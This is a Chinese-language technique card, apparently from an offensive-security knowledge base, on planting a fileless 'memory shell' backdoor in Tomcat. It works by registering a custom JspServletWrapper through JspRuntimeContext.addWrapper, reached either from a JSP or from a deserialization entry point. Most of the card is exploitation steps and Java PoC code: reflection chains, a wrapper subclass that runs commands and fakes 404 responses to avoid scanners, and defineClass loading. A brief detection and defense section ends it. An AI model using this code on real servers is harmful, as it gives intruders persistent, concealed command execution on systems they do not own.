---
id: web-java-component-tomcat-jsp-wrapper-runtime-context-memshell
title: Tomcat JSP 型内存马：JspServletWrapper 子类覆写 service + JspRuntimeContext.addWrapper 绑定 URI，无文件落地且可伪造 404
type: scenario
domain: web
path: web/java/component/tomcat
technique: tomcat-jsp-wrapper-runtime-context-memshell
aliases:
- JSP 型内存马
- JspServletWrapper 内存马
- JspRuntimeContext addWrapper
- addWrapper 内存马
- 无文件 JSP 后门
- MemJspServletWrapper
- Tomcat JSP 内存驻留
tags:
- java
- tomcat
- jasper
- memshell
- jsp
- wrapper
- persistence
- deserialization
- webshell
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-16'
verification:
  verified_by: verifier-V837
  verified_at: '2026-11-16T00:17:58+08:00'
  notes: 已对照原文核对：serviceJspFile 先 rctxt.getWrapper(jspUri) 再 new JspServletWrapper+addWrapper、mustCompile 触发编译、JspRuntimeContext.addWrapper 注册、覆写 service 命令执行/无参伪造 jsp.error.file.not.found 404、JSP 反射链 request→Request→MappingData.wrapper→StandardWrapper.instance→config/options/rctxt、反序列化路径 WebappClassLoaderBase→StandardRoot→StandardContext.children[“jsp”]→defineClass 加载并注册、MappingData 包名 7 vs 8/9 均与原文一致。severity 采用 high 与库内其他 Tomcat 内存马卡一致（本篇高风险为 RCE/持久化，confidence=medium 反映原文无运行成功截图）；medium 作为 confidence 合理。未验证点：未实测；JDK9+ 模块化下反射 defineClass/setAccessible 可能受限，Tomcat 版本字段差异需以目标为准。
---

## 一句话结论

Tomcat 处理 JSP 时会先在 `JspRuntimeContext` 里按 URI 查找 `JspServletWrapper`，找不到才编译落地；只要能执行一次 Java/JSP 或反序列化，就能反射拿到 `JspServlet` 的 `rctxt`，调用 `JspRuntimeContext.addWrapper("/tyskill.jsp", memjsp)` 把一个自定义 `JspServletWrapper` 子类绑定到该 URI——子类覆写 `service` 直接执行命令（或伪造 404），请求不再触发 JSP 编译、也不产生文件落地，形成 JSP 型内存马。

## 原理

- **JSP 请求的查表逻辑**：`JspServlet#serviceJspFile` 先在 `JspRuntimeContext` 中按 JSP URI 查找 `JspServletWrapper`；若不存在才创建 wrapper 并编译 JSP（`JspServletWrapper` 的 `mustCompile` 初始为 true 触发 compile）。因此控制 `JspRuntimeContext` 中的 URI→wrapper 映射，就能在内存中截获对该 JSP 路径的请求，完全跳过编译与磁盘文件。
- **注册 API**：`JspRuntimeContext.addWrapper(String jspUri, JspServletWrapper jsw)` 正是这张映射表的写入口；把自定义 wrapper 实例加进去后，请求该 URI 时 `serviceJspFile` 直接调用 `wrapper.service(request, response, precompile)`。
- **自定义 wrapper**：继承 `JspServletWrapper`，构造器传 `(ServletConfig, Options, JspRuntimeContext)`（jspUri 可任意），覆写 `service(HttpServletRequest, HttpServletResponse, boolean)`：有参数时 `Runtime.exec` 执行并回显，无参数时用 `Localizer.getMessage("jsp.error.file.not.found", ...)` + `response.sendError(404, msg)` 伪造正常 404，降低被扫描发现概率。
- **JSP 注入路径（反射链）**：从 JSP 隐式对象 `request` 取其私有字段 `request`（`org.apache.catalina.connector.Request`）→ `getMappingData()` → 私有字段 `wrapper`（当前请求的 JSP Wrapper）→ 私有字段 `instance`（即 `JspServlet`）→ `config`/`options`/`rctxt` 三个字段，得到 `ServletConfig`、`EmbeddedServletOptions`、`JspRuntimeContext`，再实例化并 `addWrapper`。
- **反序列化注入路径**：正常 Servlet 拿不到 `JspServlet` 时，用 java-object-searcher 在线程对象图中按字段类型 `JspServlet`/`JspRuntimeContext` 搜索；另一个稳定路径是 `WebappClassLoaderBase.getResources()` → `StandardRoot.getContext()` → `StandardContext` → 继承自 `ContainerBase` 的 `children` map → `get("jsp")` 得到 JSP Wrapper → `instance` → `config/options/rctxt`。在 `AbstractTranslet` 构造器（TemplatesImpl 反序列化触发点）中完成这些反射，再用反射 `ClassLoader.defineClass` 加载内嵌的 `MemJspServletWrapper` 字节码、实例化并 `addWrapper`，即可从反序列化入口直接注入内存马，无需 JSP 文件。
- **版本差异**：`MappingData` 的包名 Tomcat 7 为 `org.apache.tomcat.util.http.mapper.MappingData`，Tomcat 8/9 为 `org.apache.catalina.mapper.MappingData`；反射前需按目标版本选择。
- **为什么有效**：JSP 的 servlet 处理类本质也是容器内的 Servlet，只是多了一层 JSP 编译/查表逻辑；拦截查表入口即可绕过编译，且注册的对象在内存中，删除/不存在 JSP 文件不影响访问。
- **局限**：JSP 型内存马通常会引入非原生的 `JspServletWrapper` 子类，类名/类加载器特征容易被查杀；在 MVC 架构中直接访问 JSP 路径的场景有限。

## 触发条件

- 目标为 Tomcat + Jasper（JSP 支持开启），版本 7/8/9 均符合上述结构。
- 攻击者已能执行一次 JSP（写入或已有 webshell）或任意 Java 代码/反序列化（如 TemplatesImpl）。
- 无 SecurityManager 阻止反射访问 `setAccessible`；目标 URI 路径未被现有业务占用。
- 需要 `JspServlet`、`JspRuntimeContext`、`JspServletWrapper` 等 Jasper 类在 classpath 中（Tomcat 默认满足）。

## 利用步骤

1. 准备命令执行型 `JspServletWrapper` 子类（覆写 `service`，带参数执行命令、无参数伪造 404），编译为字节码并 Base64 内嵌。
2. **JSP 路径**：在 JSP 中反射 `request.request` → `getMappingData()` → `wrapper` → `instance` → `config/options/rctxt`；实例化自定义 wrapper，`rctxt.addWrapper("/tyskill.jsp", memjsp)`。
3. **反序列化路径**：在 `AbstractTranslet` 构造器中用 `WebappClassLoaderBase` → `StandardRoot` → `StandardContext` → `children.get("jsp")` 取 JSP Wrapper，再取 `instance/config/options/rctxt`；用反射 `defineClass` 加载自定义 wrapper 字节码并实例化，`addWrapper`。
4. 访问 `http://target/tyskill.jsp?jspservlet=whoami` 验证命令回显；不带参数应返回伪造的 404。
5. 删除注入用 JSP 文件或清理反序列化入口后，再次访问该路径确认仍可用（内存驻留），重启 Tomcat 后失效。

## PoC

关键注册逻辑（JSP 路径，原文）：

```java
// 反射取 JspServlet 的 config/options/rctxt
Field _wrapper = mappingData.getClass().getDeclaredField("wrapper"); _wrapper.setAccessible(true);
Wrapper __wrapper = (Wrapper) _wrapper.get(mappingData);
Field _jspServlet = __wrapper.getClass().getDeclaredField("instance"); _jspServlet.setAccessible(true);
Servlet __jspServlet = (Servlet) _jspServlet.get(__wrapper);
// config / options / rctxt 同理反射
JspServletWrapper memjsp = new MemJspServletWrapper(__servletConfig, __option, __jspRuntimeContext);
__jspRuntimeContext.addWrapper("/tyskill.jsp", memjsp);
```

自定义 wrapper 核心：

```java
class MemJspServletWrapper extends JspServletWrapper {
    public MemJspServletWrapper(ServletConfig config, Options options, JspRuntimeContext rctxt) {
        super(config, options, "", rctxt);
    }
    @Override
    public void service(HttpServletRequest request, HttpServletResponse response, boolean precompile)
            throws ServletException, IOException, FileNotFoundException {
        String cmd = request.getParameter("jspservlet");
        if (cmd != null) { /* Runtime.exec 执行并回显 */ }
        else {
            String msg = Localizer.getMessage("jsp.error.file.not.found", new Object[]{"/tyskill.jsp"});
            response.sendError(404, msg); // 伪造 404
        }
    }
}
```

反序列化路径要点：

```java
WebappClassLoaderBase cl = (WebappClassLoaderBase) Thread.currentThread().getContextClassLoader();
StandardContext ctx = (StandardContext) ((StandardRoot) cl.getResources()).getContext();
Wrapper jspWrapper = (Wrapper) getFieldValue(ctx, "children").get("jsp");
Servlet jspServlet = (Servlet) getFieldValue(jspWrapper, "instance");
// 反射 ClassLoader.defineClass 加载 MemJspServletWrapper 字节码
JspServletWrapper memjsp = (JspServletWrapper) clazz.getDeclaredConstructor(
        ServletConfig.class, Options.class, JspRuntimeContext.class)
        .newInstance(servletConfig, options, jspRuntimeContext);
jspRuntimeContext.addWrapper("/tyskill.jsp", memjsp);
```

## 变体与关联

- **变体**：不覆写 `service` 而覆写 `JspServletWrapper` 其他回调；或改用已有的合法编译产物 wrapper 做代理。
- **变体**：注入点可为 JSP、反序列化（TemplatesImpl/AbstractTranslet）、表达式注入等任意 Java 代码执行；对象搜索用 [[java-memshell-thread-object-graph-field-search]]。
- **关联**：[[web-java-component-tomcat-standardcontext-servlet-memshell]]（StandardContext 注册普通 Servlet 型内存马，本文开头的前置手法）、[[web-java-classloader-jsp-memory-servlet-webshell]]（JSP 内 defineClass + 动态注册 Servlet）、[[web-java-component-tomcat-filter-memshell-js-hijack-credential-theft]] 等其它类型内存马卡。
- **边界**：Tomcat 版本升级可能改变 `JspRuntimeContext`/`JspServletWrapper` 内部字段与 `serviceJspFile` 行为；开启 SecurityManager 或自定义 ClassLoader 隔离 Jasper 类时反射链可能失效；自定义 wrapper 类名/类加载器易被内存马查杀工具识别。

## 检测与防御

- **检测**：JSP/反序列化流量中出现 `JspRuntimeContext`、`addWrapper`、`JspServletWrapper`、`MappingData`、`defineClass` 等反射组合；进程中出现非 `org.apache.jasper` 包名的 `JspServletWrapper` 子类；JspRuntimeContext 映射表存在指向不存在 JSP 文件的 URI；访问不存在的 JSP 时返回自定义 404 或命令回显。
- **防御**：及时清理上传/写入的 JSP 与反序列化入口；为 Jasper 类启用模块/类加载隔离；部署 RASP/内存马扫描（检测 JspRuntimeContext wrapper 异常与可疑子类）；限制反射 `setAccessible` 和 `ClassLoader.defineClass` 的使用；重启容器可清除驻留的 JSP 型内存马。
